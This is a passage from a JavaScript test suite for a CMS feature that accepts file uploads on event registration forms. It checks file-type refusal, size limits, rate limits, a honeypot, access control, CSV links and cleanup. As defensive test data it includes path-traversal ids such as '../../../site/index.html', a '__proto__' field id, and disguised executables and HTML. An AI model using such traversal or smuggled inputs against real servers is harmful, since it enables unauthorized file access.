  check('the answer is for any site (a published page may be on another host) and names no address', r.headers['access-control-allow-origin'] === '*' && !/https?:|storage|events\//.test(r.text), r.text);
  var r2 = await up(BASE, PDF);
  check('the same file again has another name', r2.status === 200 && r2.json.file.token !== tok);

  var kinds = [['docx', DOCX, 'a.docx'], ['pptx', PPTX, 'a.pptx'], ['xlsx', XLSX, 'a.xlsx'], ['doc', DOC, 'a.doc'], ['ppt', PPT, 'a.ppt'], ['xls', XLS, 'a.xls']];
  for (var i = 0; i < kinds.length; i++) {
    var rk = await up(Object.assign({}, BASE, { name: kinds[i][2] }), kinds[i][1]);
    check('a documents field takes ' + kinds[i][0], rk.status === 200 && rk.json.file.kind === kinds[i][0] && rk.json.file.name === kinds[i][2], JSON.stringify(rk.json));
  }
  var rj = await up(Object.assign({}, BASE, { fieldId: 'photo', name: 'me.jpeg' }), JPG), rp = await up(Object.assign({}, BASE, { fieldId: 'photo', name: 'me.PNG' }), PNG);
  check('a pictures field takes JPG and PNG', rj.status === 200 && rj.json.file.kind === 'jpg' && rj.json.file.name === 'me.jpg' && rp.status === 200 && rp.json.file.kind === 'png' && rp.json.file.name === 'me.png', JSON.stringify([rj.json, rp.json]));
  var rb1 = await up(Object.assign({}, BASE, { fieldId: 'anything' }), PNG), rb2 = await up(Object.assign({}, BASE, { fieldId: 'anything' }), XLSX);
  check('"documents and pictures" takes either', rb1.status === 200 && rb2.status === 200);

  var before = Object.keys(OBJECTS).length;
  var bad = [['a program renamed .pdf', EXE, 'invoice.pdf'], ['an .html', HTML, 'page.html'], ['an .html renamed .pdf', HTML, 'page.pdf'], ['an .svg', SVG, 'logo.svg'], ['an .svg renamed .png', SVG2, 'logo.png'],
    ['a zip', ZIP, 'files.zip'], ['a zip renamed .docx', ZIP, 'files.docx'], ['a script', SCRIPT, 'run.pdf'], ['a Word file with macros', DOCM, 'a.docx'], ['an installer renamed .doc', MSI, 'a.doc'], ['gzip', GZIP, 'a.pdf']];
  for (i = 0; i < bad.length; i++) {
    for (var fi = 0; fi < 2; fi++) {
      var fieldId = fi ? 'anything' : 'supporting_document';
      var rbad = await up(Object.assign({}, BASE, { fieldId: fieldId, name: bad[i][2] }), bad[i][1]);
      check(bad[i][0] + ' is refused (' + fieldId + ')', rbad.status === 415 && rbad.json.code === 'wrong-kind' && rbad.json.error === forms.FILE_WRONG_KIND[fi ? 'both' : 'documents'], JSON.stringify(rbad.json));
    }
  }
  var rw1 = await up(Object.assign({}, BASE, { fieldId: 'photo', name: 'a.png' }), PDF), rw2 = await up(Object.assign({}, BASE, { name: 'a.pdf' }), PNG);
  check('a PDF on a pictures field, and a picture on a documents field, are refused in that field\'s words', rw1.status === 415 && rw1.json.error === forms.FILE_WRONG_KIND.pictures && rw2.status === 415 && rw2.json.error === forms.FILE_WRONG_KIND.documents);
  check('a declared type is not believed', (await up(BASE, EXE, { headers: { 'content-type': 'application/pdf' } })).status === 415);
  check('nothing refused was stored', Object.keys(OBJECTS).length === before, Object.keys(OBJECTS).length + ' vs ' + before);

  var rbig = await up(BASE, pad(PDF, 10 * MB + 1));
  check('10 MB and one byte is refused', rbig.status === 413 && rbig.json.code === 'too-large' && rbig.json.error === forms.FILE_TOO_LARGE, JSON.stringify(rbig.json));
  var rbig2 = await up(BASE, pad(PDF, 10 * MB + 1), { headers: { 'content-length': '5' } });
  check('… also when it says it is smaller', rbig2.status === 413);
  var rbig3 = await up(BASE, PDF, { headers: { 'content-length': String(10 * MB + 1) } });
  check('… and by what it declares, before anything is looked up', rbig3.status === 413);
  var rmax = await up(BASE, pad(PDF, 10 * MB));
  check('exactly 10 MB is taken', rmax.status === 200 && rmax.json.file.size === 10 * MB);
  delete OBJECTS['events/awards/form-uploads-tmp/nominate/supporting_document/' + rmax.json.file.token];
  check('nothing at all is refused', (await up(BASE, Buffer.alloc(0))).status === 400);

  var n0 = Object.keys(OBJECTS).length;
  var rd = await up(Object.assign({}, BASE, { eventId: 'draft-ev' }), PDF);
  check('an event that is not published takes no file', rd.status === 404 && rd.json.code === 'unavailable', JSON.stringify(rd.json));
  check('… nor one that does not exist, in the same words', (function (x) { return x.status === 404 && x.json.error === rd.json.error; })(await up(Object.assign({}, BASE, { eventId: 'no-such-event' }), PDF)));
  var rpv = await up(Object.assign({}, BASE, { eventId: 'draft-ev', preview: '1' }), PDF);
  check('a test from the preview needs a sign-in', rpv.status === 401 && rpv.json.code === 'sign-in');
  var rpv2 = await up(Object.assign({}, BASE, { eventId: 'draft-ev', preview: '1' }), PDF, { cookie: 'maker' });
  check('… and works for a signed-in team member', rpv2.status === 200, JSON.stringify(rpv2.json));
  var rpv3 = await up(Object.assign({}, BASE, { eventId: 'draft-ev', preview: '1' }), PDF, { cookie: 'hronly' });
  check('… of that event\'s portal only', rpv3.status === 401);
  check('an event that takes no registrations takes no file', (await up(Object.assign({}, BASE, { eventId: 'shut-ev' }), PDF)).status === 403);
  var rf = await up(Object.assign({}, BASE, { formId: 'no-such-form' }), PDF);
  check('a form the event does not have', rf.status === 404 && rf.json.code === 'form-missing', JSON.stringify(rf.json));
  check('a form that takes no responses', (function (x) { return x.status === 403 && x.json.code === 'form-closed'; })(await up(Object.assign({}, BASE, { formId: 'closed-form' }), PDF)));
  var rfd = await up(Object.assign({}, BASE, { fieldId: 'entry_title' }), PDF);
  check('a field that is not a File upload', rfd.status === 404 && rfd.json.code === 'field-missing', JSON.stringify(rfd.json));
  check('a field the form does not have', (await up(Object.assign({}, BASE, { fieldId: 'nothing_here' }), PDF)).status === 404);
  check('the consent box is not one', (await up(Object.assign({}, BASE, { fieldId: 'consent' }), PDF)).status === 404);
  var badIds = [{ eventId: '../awards' }, { eventId: 'import-abc' }, { formId: 'Nominate' }, { formId: '../x' }, { fieldId: 'a/b' }, { fieldId: '__proto__' }, { fieldId: '' }, { formId: '' }];
  for (i = 0; i < badIds.length; i++) {
    var ri = await up(Object.assign({}, BASE, badIds[i]), PDF);
    check('ids that are not ids are refused: ' + JSON.stringify(badIds[i]), ri.status === 400 || ri.status === 404, ri.status);
  }
  check('nothing of all that was stored (but the signed-in test)', Object.keys(OBJECTS).length === n0 + 1, Object.keys(OBJECTS).length - n0);

  BUCKET_CALLS.length = 0;
  var nh = Object.keys(OBJECTS).length;
  var rh = await up(Object.assign({}, BASE, { website: 'https://spam.example' }), PDF);
  check('the honeypot: told what a person would be told', rh.status === 200 && rh.json.ok === true && forms.FILE_TOKEN_RE.test(rh.json.file.token), JSON.stringify(rh.json));
  check('… and nothing is stored or even looked up', Object.keys(OBJECTS).length === nh && BUCKET_CALLS.length === 0, JSON.stringify(BUCKET_CALLS));
  var rh2 = await up(Object.assign({}, BASE, { eventId: 'draft-ev', website: 'x' }), EXE);
  check('… whatever the event or the file', rh2.status === 200);

  var limited = [];
  for (i = 0; i < FF.UPLOAD_EVENT_LIMIT + 1; i++) limited.push((await up(Object.assign({}, BASE, { fieldId: 'photo', name: 'p.png' }), PNG, { ip: '203.0.113.9' })).status);
  check('one address: ' + FF.UPLOAD_EVENT_LIMIT + ' uploads to an event in five minutes, then asked to wait', limited.slice(0, FF.UPLOAD_EVENT_LIMIT).every(function (s) { return s === 200; }) && limited[FF.UPLOAD_EVENT_LIMIT] === 429, limited.join());
  check('… which another address is not held to', (await up(Object.assign({}, BASE, { fieldId: 'photo', name: 'p.png' }), PNG, { ip: '203.0.113.10' })).status === 200);
  check('… and another event from the first address is its own count', (await up(Object.assign({}, BASE, { eventId: 'hr-ev' }), PDF, { ip: '203.0.113.9' })).status === 200);
  var limSrc = fs.readFileSync(path.join(__dirname, 'form-files.js'), 'utf8');
  check('the limits are the ones the registration route counts with (lib/http.js rateLimit, per address)', /H\.rateLimit\('form-file:' \+ ip, UPLOAD_LIMIT, UPLOAD_WINDOW_MS\)/.test(limSrc) && /H\.rateLimit\('form-file-ev:' \+ eventId \+ ':' \+ ip, UPLOAD_EVENT_LIMIT, UPLOAD_WINDOW_MS\)/.test(limSrc));
  check('nothing was ever made public, and no address was ever signed', BUCKET_CALLS.every(function (c) { return c[0] !== 'makePublic' && c[0] !== 'getSignedUrl'; }) && !/makePublic\s*\(|getSignedUrl|publicUrl\s*\(/.test(limSrc.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/[^\n]*/g, '')));
  check('the browser may ask first from another host', (await call('OPTIONS', '/api/public/form-file?eventId=awards')).status === 204);
  check('the route is reached without a sign-in (the gate\'s public list)', require('./access').isPublic({ method: 'POST', headers: {} }, '/api/public/form-file') === true);

  /* ---------- the response keeps the reference ---------- */
  function register(answers, extra) {
    return call('POST', '/api/register', { body: Object.assign({ eventId: 'awards', formId: 'nominate', answers: answers, consent: true, website: '' }, extra || {}) });
  }
  var photoUp = await up(Object.assign({}, BASE, { fieldId: 'photo', name: 'me.png' }), PNG);
  var reg = await register({ email: 'asha@example.com', entry_title: 'Cloud', supporting_document: { file: tok, name: 'lies.exe', size: 1 }, photo: { file: photoUp.json.file.token } });
  check('a response with its files is stored', reg.status === 200 && reg.json.ok === true, JSON.stringify(reg.json));
  var regDoc = DOCS['events/awards/registrations/' + reg.json.id];
  check('it keeps the reference, with the name, size and kind the server found', !!regDoc && JSON.stringify(regDoc.answers.supporting_document) === JSON.stringify({ file: tok, name: 'case-study.pdf', size: PDF.length, kind: 'pdf' }) &&
    regDoc.answers.photo.file === photoUp.json.file.token && regDoc.answers.photo.kind === 'png' && regDoc.answerLabels.supporting_document === 'Supporting document' && regDoc.answers.entry_title === 'Cloud', JSON.stringify(regDoc && regDoc.answers));
  var keptName = 'events/awards/form-files/nominate/supporting_document/' + tok;
  check('the file is kept, apart from the temporaries, and still private', !!OBJECTS[keptName] && OBJECTS[keptName].buffer.equals(PDF) && FF.keptPath('awards', 'nominate', 'supporting_document', tok) === keptName && BUCKET_CALLS.every(function (c) { return c[0] !== 'makePublic'; }));
  check('the stored response holds no address of the file', !/https?:\/\/|storage\.googleapis|form-files/.test(JSON.stringify(regDoc.answers)));

  var missing = await register({ email: 'b@example.com', supporting_document: { file: 'f'.repeat(32) } });
  check('a reference to no upload: attach it again, on that field', missing.status === 400 && missing.json.fields && missing.json.fields.supporting_document === 'Please attach the file for Supporting document again.' && missing.json.error === missing.json.fields.supporting_document, JSON.stringify(missing.json));
  var wrongField = await register({ email: 'c@example.com', supporting_document: { file: photoUp.json.file.token } });
  check('an upload made for another field is not this field\'s', wrongField.status === 400 && !!wrongField.json.fields.supporting_document);
  var hrUp = await up(Object.assign({}, BASE, { eventId: 'hr-ev' }), PDF);
  var wrongEvent = await register({ email: 'd@example.com', supporting_document: { file: hrUp.json.file.token } });
  check('… nor one made for another event', wrongEvent.status === 400 && !!wrongEvent.json.fields.supporting_document);
  var none = await register({ email: 'e@example.com' });
  check('a required file that was not attached', none.status === 400 && none.json.fields.supporting_document === 'Please attach a file for Supporting document.', JSON.stringify(none.json));
  var shapes = await register({ email: 'f@example.com', supporting_document: { file: '../../../site/index.html' } });
  check('a reference that is a path is refused before anything is looked for', shapes.status === 400 && !!shapes.json.fields.supporting_document);
  check('none of those stored a response or kept a file', Object.keys(DOCS).filter(function (k) { return k.indexOf('events/awards/registrations/') === 0; }).length === 1 && objectsUnder('events/awards/form-files/').length === 2, objectsUnder('events/awards/form-files/').join());

  var again = await up(BASE, PDF);
  var dup = await register({ email: 'asha@example.com', supporting_document: { file: again.json.file.token } });
  check('a response that is refused (the same email again) keeps no file', dup.status === 409 && !OBJECTS['events/awards/form-files/nominate/supporting_document/' + again.json.file.token], JSON.stringify(dup.json));
  check('… and its upload is still there for the next try', !!OBJECTS['events/awards/form-uploads-tmp/nominate/supporting_document/' + again.json.file.token]);
  var pot = await register({ email: 'bot@example.com', supporting_document: { file: again.json.file.token } }, { website: 'x' });
  check('the honeypot on the form: nothing kept', pot.status === 200 && !OBJECTS['events/awards/form-files/nominate/supporting_document/' + again.json.file.token]);
  var second = await register({ email: 'ravi@example.com', supporting_document: { file: again.json.file.token } });
  check('the next try, with that upload, goes through', second.status === 200 && DOCS['events/awards/registrations/' + second.json.id].answers.supporting_document.file === again.json.file.token);

  /* ---------- uploads never submitted are removed when a day old ---------- */
  var stale = await up(BASE, PDF), fresh = await up(BASE, PDF);
  var staleName = 'events/awards/form-uploads-tmp/nominate/supporting_document/' + stale.json.file.token, freshName = 'events/awards/form-uploads-tmp/nominate/supporting_document/' + fresh.json.file.token;
  OBJECTS[staleName].metadata.timeCreated = new Date(Date.now() - 25 * 3600 * 1000).toISOString();
  OBJECTS[tmpName].metadata.timeCreated = new Date(Date.now() - 49 * 3600 * 1000).toISOString();
  var otherEvent = 'events/hr-ev/form-uploads-tmp/nominate/supporting_document/' + hrUp.json.file.token;
  OBJECTS[otherEvent].metadata.timeCreated = new Date(Date.now() - 49 * 3600 * 1000).toISOString();
  var keptBefore = objectsUnder('events/awards/form-files/').length;
  var removed = await FF.sweep(FB, 'awards', { force: true });
  check('a temporary upload older than a day is removed', removed === 2 && !OBJECTS[staleName] && !OBJECTS[tmpName], String(removed));
  check('a newer one stays', !!OBJECTS[freshName]);
  check('a kept file is never touched, however old', objectsUnder('events/awards/form-files/').length === keptBefore && !!OBJECTS[keptName]);
  check('another event\'s uploads are not this event\'s to remove', !!OBJECTS[otherEvent]);
  check('it is done after a submitted response and after an upload, at most every ten minutes per event', /if \(hasFiles\) formFiles\(\)\.sweep\(fb, eventId\);/.test(fs.readFileSync(path.join(__dirname, 'api-audience.js'), 'utf8')) && /sweep\(fb, eventId\);/.test(limSrc) && (await FF.sweep(FB, 'awards')) === 0);
  OBJECTS[freshName].metadata.timeCreated = new Date(Date.now() - 25 * 3600 * 1000).toISOString();
  check('… so a second look within ten minutes waits', (await FF.sweep(FB, 'awards')) === 0 && !!OBJECTS[freshName]);
  check('a day is 24 hours', FF.TEMP_MAX_AGE_MS === 24 * 3600 * 1000);
  for (i = 0; i < 450; i++) OBJECTS['events/sweep-ev/form-uploads-tmp/nominate/doc/' + String(i).padStart(32, '0')] = { buffer: PDF, metadata: { timeCreated: T0, metadata: {} } };
  check('many of them: every page is looked through', (await FF.sweep(FB, 'sweep-ev', { force: true })) === 450 && objectsUnder('events/sweep-ev/').length === 0);
  check('a bucket that cannot be listed costs nothing', (await FF.sweep({ bucket: { getFiles: function () { return Promise.reject(new Error('down')); } } }, 'awards', { force: true })) === 0);

  /* ---------- the team's side: the list, the download, the CSV ---------- */
  var LIST = '/api/event/registrations?eventId=awards', FILE = '/api/event/registrations/file?eventId=awards&id=' + reg.json.id + '&field=supporting_document';
  var list = await call('GET', LIST, { who: 'maker' });
  var item = list.json && list.json.items.filter(function (x) { return x.id === reg.json.id; })[0];
  check('the list gives the file as its name and size, with the response', list.status === 200 && !!item && item.answers.supporting_document.name === 'case-study.pdf' && item.answers.supporting_document.size === PDF.length && !/https?:\/\//.test(JSON.stringify(item.answers)), JSON.stringify(item && item.answers));

  var dl = await call('GET', FILE, { who: 'maker' });
  check('a signed-in team member downloads it', dl.status === 200 && dl.buffer.equals(PDF), dl.status + ' ' + dl.text.slice(0, 80));
  check('as a download, of what it is, that no browser opens in the page or keeps', dl.headers['content-type'] === 'application/pdf' && /^attachment; filename="case-study\.pdf"/.test(dl.headers['content-disposition']) && dl.headers['x-content-type-options'] === 'nosniff' &&
    /no-store/.test(dl.headers['cache-control']) && /private/.test(dl.headers['cache-control']) && dl.headers['content-security-policy'] === 'sandbox' && !dl.headers['access-control-allow-origin'], JSON.stringify(dl.headers));
  check('the app\'s sign-in cookie is enough (a plain link in the list or the CSV)', (await call('GET', FILE, { cookie: 'maker' })).status === 200);
  var out = await call('GET', FILE);
  check('signed out: refused, with nothing of the file', out.status === 401 && out.text.indexOf('%PDF') === -1, out.status);
  var people = [['maker', 200], ['viewer', 200], ['hronly', 403], ['nosection', 403], ['speakersonly', 403], ['booksonly', 403], ['blocked', 403]];
  for (i = 0; i < people.length; i++) {
    var a = await call('GET', LIST, { who: people[i][0] }), b = await call('GET', FILE, { who: people[i][0] }), c = await call('GET', FILE, { cookie: people[i][0] });
    check(people[i][0] + ': the file is open exactly when the list of responses is (' + people[i][1] + ')', a.status === people[i][1] && b.status === people[i][1] && c.status === people[i][1] && (b.status === 200 || (b.json && b.json.code === a.json.code)) && (b.status === 200) === b.buffer.equals(PDF),
      a.status + ' / ' + b.status + ' / ' + c.status + ' ' + JSON.stringify(b.json));
  }
  var codes = {};
  for (i = 0; i < people.length; i++) codes[people[i][0]] = ((await call('GET', FILE, { who: people[i][0] })).json || {}).code;
  check('another portal, no Registrations section, no Events product, Books only: each refused for its own reason', codes.hronly === 'not-your-portal' && codes.nosection === 'no-section' && codes.speakersonly === 'no-product' && codes.booksonly === 'books-only', JSON.stringify(codes));
  var AC = require('./access-control');
  check('the route is read as a response is: Viewer, the Events product, the Registrations section', AC.needFor('GET', '/api/event/registrations/file') === AC.needFor('GET', '/api/event/registrations') &&
    AC.productFor('GET', '/api/event/registrations/file') === AC.productFor('GET', '/api/event/registrations') && JSON.stringify(AC.sectionsFor('GET', '/api/event/registrations/file')) === JSON.stringify(AC.sectionsFor('GET', '/api/event/registrations')));
  check('the hr person does get an hr event\'s list (so the refusal above is the portal)', (await call('GET', '/api/event/registrations?eventId=hr-ev', { who: 'hronly' })).status === 200);
  var head = await call('HEAD', FILE, { who: 'maker' });
  check('HEAD says what it is and sends nothing', head.status === 200 && head.buffer.length === 0 && head.headers['content-length'] === String(PDF.length));
  check('the photo comes back as a picture, still as a download', (function (x) { return x.status === 200 && x.headers['content-type'] === 'image/png' && /^attachment; filename="me\.png"/.test(x.headers['content-disposition']) && x.buffer.equals(PNG); })(await call('GET', FILE.replace('supporting_document', 'photo'), { who: 'maker' })));
  check('a field of the response that is not a file', (await call('GET', FILE.replace('supporting_document', 'entry_title'), { who: 'maker' })).status === 404);
  check('a field the response does not have', (await call('GET', FILE.replace('supporting_document', 'anything'), { who: 'maker' })).status === 404);
  check('a response that is not there', (await call('GET', FILE.replace(reg.json.id, 'nobody'), { who: 'maker' })).status === 404);
  check('ids that are not ids', (await call('GET', FILE.replace('supporting_document', '..%2F..%2Fsite'), { who: 'maker' })).status === 400 && (await call('GET', FILE.replace(reg.json.id, '..%2Fx'), { who: 'maker' })).status === 400);
  check('the same response asked through another event is not found', (await call('GET', FILE.replace('eventId=awards', 'eventId=hr-ev'), { who: 'maker' })).status === 404);
  /* a response whose stored answer was tampered with cannot reach another object */
  DOCS['events/awards/registrations/tampered'] = { email: 'x@y.in', formId: 'nominate', createdAt: T0, status: 'confirmed', answers: { supporting_document: { file: '../../../site/index.html', name: 'x' } } };
  check('a stored reference that is not one opens nothing', (await call('GET', FILE.replace(reg.json.id, 'tampered'), { who: 'maker' })).status === 404);
  delete DOCS['events/awards/registrations/tampered'];
  /* what is served is what the bytes are, whatever the record says */
  DOCS['events/awards/registrations/odd'] = { email: 'x@y.in', formId: 'nominate', createdAt: T0, status: 'confirmed', answers: { supporting_document: { file: '9'.repeat(32), name: 'page.html', kind: 'pdf' } } };
  OBJECTS['events/awards/form-files/nominate/supporting_document/' + '9'.repeat(32)] = { buffer: HTML, metadata: {} };
  var odd = await call('GET', FILE.replace(reg.json.id, 'odd'), { who: 'maker' });
  check('bytes that are not one of the kinds are only ever a plain download', odd.status === 200 && odd.headers['content-type'] === 'application/octet-stream' && /^attachment; filename="page"/.test(odd.headers['content-disposition']) && odd.headers['content-security-policy'] === 'sandbox', JSON.stringify(odd.headers));
  delete DOCS['events/awards/registrations/odd'];
  delete OBJECTS['events/awards/form-files/nominate/supporting_document/' + '9'.repeat(32)];

  var csv = await call('GET', '/api/event/registrations/export?eventId=awards&formId=nominate', { who: 'maker' });
  var lines = csv.text.replace(/^\ufeff/, '').split('\r\n').filter(Boolean);
  function cells(l) { return l.slice(1, -1).split('","'); }
  var headRow = cells(lines[0]), row = lines.map(cells).filter(function (c) { return c.indexOf('asha@example.com') !== -1; })[0] || [];
  var nameAt = headRow.indexOf('Supporting document'), linkAt = headRow.indexOf('Supporting document (link)');
  check('the CSV has the file\'s name and, beside it, a link', csv.status === 200 && nameAt !== -1 && linkAt === nameAt + 1 && headRow.indexOf('Photo (link)') === headRow.indexOf('Photo') + 1, lines[0]);
  check('the name is the file\'s', row[nameAt] === 'case-study.pdf' && row[headRow.indexOf('Photo')] === 'me.png', row.join(' | '));
  check('the link is to the signed-in route, on the address the export was asked at', row[linkAt] === 'https://cms.example/api/event/registrations/file?eventId=awards&id=' + reg.json.id + '&field=supporting_document', row[linkAt]);
  check('… which is the very address the download answers at', (await call('GET', row[linkAt].replace('https://cms.example', ''), { cookie: 'maker' })).buffer.equals(PDF));
  check('never a public link, the bucket or the stored name', !/storage\.googleapis|firebasestorage|form-files|form-uploads-tmp/.test(csv.text) && csv.text.indexOf(tok) === -1);
  check('a response with no file there has two empty cells', (function () { var r2nd = lines.map(cells).filter(function (c) { return c.indexOf('ravi@example.com') !== -1; })[0]; return !!r2nd && r2nd[headRow.indexOf('Photo')] === '' && r2nd[headRow.indexOf('Photo (link)')] === '' && r2nd.length === headRow.length; })());
  check('a text answer keeps its one column', headRow.indexOf('Entry title') !== -1 && headRow.indexOf('Entry title (link)') === -1 && row[headRow.indexOf('Entry title')] === 'Cloud');
  var csvAll = await call('GET', '/api/event/registrations/export?eventId=awards', { who: 'maker' });
  check('the export of every form has them too', /"Supporting document","Supporting document \(link\)"/.test(csvAll.text) && csvAll.text.indexOf('&field=supporting_document') !== -1);
  check('a Viewer exports as before, and someone of another portal does not', (await call('GET', '/api/event/registrations/export?eventId=awards', { who: 'viewer' })).status === 200 && (await call('GET', '/api/event/registrations/export?eventId=awards', { who: 'hronly' })).status === 403);
  /* an event with no File upload field exports exactly the columns it had */
  seedEvent('plain-ev');
  DOCS['events/plain-ev/registrations/r1'] = { email: 'p@q.in', name: 'P Q', formId: 'register', formName: 'Register now', counts: true, status: 'confirmed', createdAt: T0, answers: { message: 'Hello' }, answerLabels: { message: 'Message' } };
  var plain = await call('GET', '/api/event/registrations/export?eventId=plain-ev', { who: 'maker' });
  check('a form without the field exports as it did', plain.status === 200 && /,"Consent","Message"\r\n/.test(plain.text) && !/\(link\)/.test(plain.text), plain.text.split('\r\n')[0]);

  /* ---------- deleting the response deletes its files ---------- */
  var del = await call('DELETE', '/api/event/registrations?eventId=awards&id=' + reg.json.id, { who: 'maker' });
  await wait();
  check('a deleted response takes its files with it', del.status === 200 && !OBJECTS[keptName] && !OBJECTS['events/awards/form-files/nominate/photo/' + photoUp.json.file.token] && !DOCS['events/awards/registrations/' + reg.json.id], del.status + ' ' + JSON.stringify(del.json));
  check('… and no other response\'s', !!OBJECTS['events/awards/form-files/nominate/supporting_document/' + again.json.file.token]);
  check('its link then says the file is gone', (await call('GET', FILE, { who: 'maker' })).status === 404);
  check('a Viewer cannot delete one (as before)', (await call('DELETE', '/api/event/registrations?eventId=awards&id=' + second.json.id, { who: 'viewer' })).status === 403);

  /* ---------- claim, on its own ---------- */
  var cl = await FF.claim(FB, 'awards', 'nominate', [{ field: 'supporting_document', token: fresh.json.file.token }, { field: 'photo', token: '0'.repeat(32) }, { field: '../x', token: 'zz' }]);
  check('claim: found files are kept, the others named', Object.keys(cl.answers).join() === 'supporting_document' && cl.missing.length === 2 && !!OBJECTS['events/awards/form-files/nominate/supporting_document/' + fresh.json.file.token], JSON.stringify(cl));
  await FF.unclaim(FB, 'awards', 'nominate', cl.answers);
  check('unclaim: the kept copy goes, the upload stays', !OBJECTS['events/awards/form-files/nominate/supporting_document/' + fresh.json.file.token] && !!OBJECTS[freshName]);
  var faulty = { bucket: { file: function () { return { getMetadata: function () { return Promise.reject(Object.assign(new Error('backend down'), { code: 503 })); } }; } } };
  check('claim: a storage fault is a fault, not "attach it again"', await FF.claim(faulty, 'awards', 'nominate', [{ field: 'supporting_document', token: tok }]).then(function () { return false; }, function () { return true; }));
  check('removeFor: a response with no file, or nothing at all, is fine', (await FF.removeFor(FB, 'awards', { formId: 'nominate', answers: { entry_title: 'x' } })) === undefined && (await FF.removeFor(FB, 'awards', null)) === undefined);

  /* ---------- where it is written down ---------- */
  var rules = fs.readFileSync(path.join(__dirname, '../../storage.rules'), 'utf8');
  check('storage.rules still lets no client in, and says where these files are', /allow read, write: if false;/.test(rules) && /form-files/.test(rules) && /form-uploads-tmp/.test(rules));
  check('the module says how an unsubmitted file is removed', /HOW A TEMPORARY FILE IS REMOVED/.test(limSrc) && /24 hours/.test(limSrc));

  if (failed) { console.error('form-files: ' + failed + ' of ' + (passed + failed) + ' checks FAILED'); process.exit(1); }
  console.log('form-files: all ' + passed + ' checks passed');
  process.exit(0);
})().catch(function (err) { console.error('form-files: the test itself failed — ' + (err && err.stack || err)); process.exit(1); });
